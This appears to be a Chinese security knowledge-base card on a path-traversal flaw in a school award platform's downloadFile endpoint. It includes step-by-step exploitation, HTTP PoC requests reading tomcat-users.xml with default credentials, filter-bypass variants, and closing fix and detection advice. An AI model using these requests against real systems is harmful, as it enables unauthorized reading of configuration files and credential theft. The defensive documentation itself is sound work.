---
id: web-generic-file-inclusion-school-award-downloadfile-filename-type-traversal
title: 校园获奖申报 downloadFile 把 fileName 与 fileType 直接拼成路径：../ 穿越下载 tomcat-users.xml，错误页还泄露 Tomcat 绝对路径
type: scenario
domain: web
path: web/generic/file-inclusion
technique: school-award-downloadfile-filename-type-path-traversal
aliases:
- 获奖申报任意文件下载
- downloadFile fileName fileType 穿越
- studentaward 下载越权
- tomcat-users.xml 读取
- Java 下载接口路径遍历
tags:
- web
- path-traversal
- arbitrary-file-read
- file-download
- tomcat
- spring
- info-disclosure
- award-platform
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V738
  verified_at: '2026-11-14T07:50:47+08:00'
  notes: 已对照原文与截图核对：downloadFile JS 把 URL basename 按 . 拆成 fileName/fileType；fileName=1&fileType=1 的 500 页回显 D:\programs\tomcat8.5\webapps\ROOT\static\provefile\1.1；截图实际请求为 fileName=../../../../conf/tomcat-users&fileType=xml（服务端补 .xml）并读回 tomcat-users.xml 默认账号。修正：一句话结论/利用步骤/PoC 三处误写成 fileName 带 .xml，已按截图改为不带后缀并注明服务端补后缀。未复跑 PoC。
---

## 一句话结论

校园获奖申报平台的 `/studentaward/downloadFile?fileName=<name>&fileType=<ext>` 把两个参数拼成 `fileName + "." + fileType` 后直接读取文件，既不校验 `../` 也不限制目录：把 `fileName` 设为 `../../../../conf/tomcat-users`、`fileType=xml`（服务端再补 `.xml`）即可下载 Tomcat 用户配置（含默认账号口令线索）；传一个不存在的 `fileName=1&fileType=1` 时 500 错误页还会回显 `D:\programs\tomcat8.5\webapps\ROOT\static\provefile\1.1` 的绝对路径。

## 原理

- **入口**：详情页渲染附件时用 JavaScript 函数 `downloadFile(url)`：取 URL 最后一个 `/` 之后的部分，再按 `.` 分割，前半作为 `fileName`、后半作为 `fileType`，然后跳转 `/studentaward/downloadFile?fileName=<fileName>&fileType=<fileType>`。
- **服务端实现缺陷**：后端把参数简单拼接为 `fileName + "." + fileType` 去 `new File(...)`/`FileInputStream` 读取，没有 `getCanonicalPath()` 目录约束、没有白名单、也没有过滤 `../` 与绝对路径。因此 `fileName` 参数可以携带任意相对路径，`fileType` 只需补上最后的扩展名。
- **路径信息泄露**：读取失败时框架把异常信息渲染到 500 页面，`FileNotFoundException` 中的绝对路径 `D:\programs\tomcat8.5\webapps\ROOT\static\provefile\1.1` 原样返回，暴露 Web 根目录、Tomcat 安装盘符与部署结构，为后续穿越提供基准。
- **穿越读取**：Windows/Linux 下 `../../../../conf/tomcat-users.xml` 从 `webapps/ROOT/static/provefile` 逐级上跳到 Tomcat 的 `conf/`，返回文件内容；`tomcat-users.xml` 中即使账号被注释也常保留默认弱口令（示例 `tomcat/tomcat`、`both/must-be-changed`、`role1/must-be-changed`），可作为横向凭据线索。
- **危害**：任意文件读取可获取配置文件、数据库口令、源码、密钥与系统文件；结合上传 JSP 等缺陷可进一步 RCE。

## 触发条件

- 目标存在按 `fileName/fileType`（或类似两个参数拼接）取文件的下载接口，且未做目录约束与路径过滤。
- 攻击者拥有可访问该接口的会话（示例为申报平台登录用户；若接口未鉴权则未授权即可）。
- 运行环境存在可读的敏感文件（Tomcat `conf/tomcat-users.xml`、`WEB-INF/web.xml`、数据库配置等）。
- 错误页会把异常/绝对路径回显给客户端（便于确定穿越层级，非必需）。

## 利用步骤

1. 在申报详情页点击附件下载，抓包确认 `downloadFile` 的实际参数命名与拼接规律（`fileName` + `fileType`）。
2. 传 `fileName=1&fileType=1`，观察 500 错误页是否回显 Web 根目录绝对路径，确定当前目录与目标目录的相对层级。
3. 构造 `fileName=../../../../conf/tomcat-users&fileType=xml`（注意服务端会补 `.` 与 `fileType`，文件名本体不要带后缀；层级按实际路径调整），重放下载；响应返回 XML 内容即穿越成功。
4. 按需读取 `../../../../conf/server.xml`、`../../../../conf/Catalina/localhost/*.xml`、应用 `WEB-INF/classes/application.properties`、`WEB-INF/web.xml`、数据库配置与密钥文件。
5. 用读到的 Tomcat 管理账号/数据库口令尝试登录管理台或数据库；若无有效凭据，继续收集源码与配置寻找下一跳。
6. Linux 目标改用 `../../../../conf/tomcat-users.xml`（相对层级可能不同）或 `/etc/passwd` 绝对路径测试。

## PoC

```http
# 1) 错误页泄露绝对路径
GET /studentaward/downloadFile?fileName=1&fileType=1 HTTP/1.1
Host: target
X-Requested-With: XMLHttpRequest
Cookie: <会话>

# 响应（500）：
# 错误描述: 系统内部错误
# D:\programs\tomcat8.5\webapps\ROOT\static\provefile\1.1 (系统找不到指定的文件。)

# 2) 目录穿越读取 Tomcat 用户配置（fileName 不带后缀，服务端补 .xml）
GET /studentaward/downloadFile?fileName=../../../../conf/tomcat-users&fileType=xml HTTP/1.1
Host: target
Cookie: <会话>

# 响应：<?xml version="1.0" encoding="UTF-8"?>
# <tomcat-users ...>
#   <role rolename="tomcat"/>
#   <role rolename="role1"/>
#   <user username="tomcat" password="tomcat" roles="tomcat"/>
#   <user username="both" password="must-be-changed" roles="tomcat,role1"/>
#   <user username="role1" password="must-be-changed" roles="role1"/>
# </tomcat-users>
```

## 变体与关联

- **参数形态变体**：可能只有一个 `fileName`/`filePath`/`path` 参数，或像本例拆成 `fileName + fileType`；`../` 可用 `..%2f`、`..\\`、双写 `....//` 等按框架解码行为调整。
- **Windows/Linux 差异**：Windows 可用 `..\..\` 与盘符绝对路径；Linux 用 `../../` 与 `/etc/passwd`。读取目标按部署环境选择。
- **同平台组合**：[[web-generic-file-upload-school-award-provefile-id-jsp-upload]]（上传 JSP 获取 RCE）、[[web-generic-auth-school-award-id-param-idor-crud]]（越权读取附件路径）。
- **同类卡**：[[web-generic-file-inclusion-monitoring-platform-downloadfile-filepath-traversal]]（另一产品的 downloadFile 路径遍历）、[[web-generic-file-inclusion-download-param-source-disclosure]]；本卡特点为 `fileName+fileType` 双参数拼接与错误页绝对路径泄露。
- **边界**：若服务端使用 `getCanonicalPath()` 校验前缀、参数白名单或对象存储 key 映射，则穿越失效；错误页关闭只影响路径探测，不影响已知部署结构下的穿越。

## 检测与防御

- **修复**：不要用客户端文件名拼路径；用服务端 ID 映射真实文件，`getCanonicalPath()` 后校验必须位于允许目录内；过滤 `../`、绝对路径与空字节，双参数拼接改为单个受控 key。
- **错误处理**：关闭详细异常回显，统一错误页；日志记录原始参数用于审计而不返回客户端。
- **检测**：下载接口参数出现 `../`、`..\\`、盘符、`/etc/`、`WEB-INF`、`tomcat-users` 等特征；同一会话连续请求不存在文件探测路径；500 页面包含绝对路径。
- **加固**：敏感文件权限最小化，Tomcat 配置目录不对应用进程可读不必要的文件；默认口令立即修改；WAF 对路径穿越特征告警（不能替代服务端校验）。
